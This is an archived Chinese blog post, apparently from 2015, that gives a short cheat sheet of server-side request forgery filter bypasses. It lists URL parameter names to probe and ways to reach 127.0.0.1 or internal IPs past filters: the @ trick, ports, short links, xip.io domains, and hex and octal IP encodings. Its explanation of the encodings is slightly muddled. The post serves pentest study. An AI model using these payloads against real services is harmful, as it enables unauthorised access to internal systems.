---
title: SSRF中的绕过姿势
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/SSRF_Bypass.html
published_at: '2015-09-18'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- bypass
- ssrf
summary: 从以下URL关键字中寻找SSRF漏洞：1234567891011121314sharewapurllinksrcsourcetargetu3gdisplaysourceURlimageURLdomain...
license: 版权归原作者所有
content_hash: sha256:c2e4f392186533ad1577356f7387cf88368edfee789e92d0319ada23a6ac10df
---

> **原文标题**：SSRF中的绕过姿势
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/SSRF_Bypass.html>
> **发布日期**：2015-09-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

从以下URL关键字中寻找SSRF漏洞：

```lasso
share
wap
url
link
src
source
target
u
3g
display
sourceURl
imageURL
domain
...
```

<http://127.0.0.1/> 被过滤的时候，可以尝试一下几种方式：

1、@

```avrasm
http://abc@127.0.0.1
```

2、添加端口号

```dts
http://127.0.0.1:8080
```

3、短地址

```dts
http://dwz.cn/11SMa
```

4、可以指向任意ip的域名：xip.io

```css
10.0.0.1.xip.io 10.0.0.1

www.10.0.0.1.xip.io 10.0.0.1

mysite.10.0.0.1.xip.io 10.0.0.1

foo.bar.10.0.0.1.xip.io 10.0.0.1
```

5、ip地址转换成进制来访问

```lsl
115.239.210.26 ＝ 16373751032
```

> 首先把这四段数字给 转成 16 进制！结果：73 ef d2 1a 然后把 73efd21a 这十六进制一起转换成8进制！访问使用<http://0x+转换后>
> 十六进制
>
> ```lsl
> 115.239.210.26 = 0x73.0xef.0xd2.0x1a
> ```

八进制

```lsl
115.239.210.26 = 0163.0357.0322.0032
```
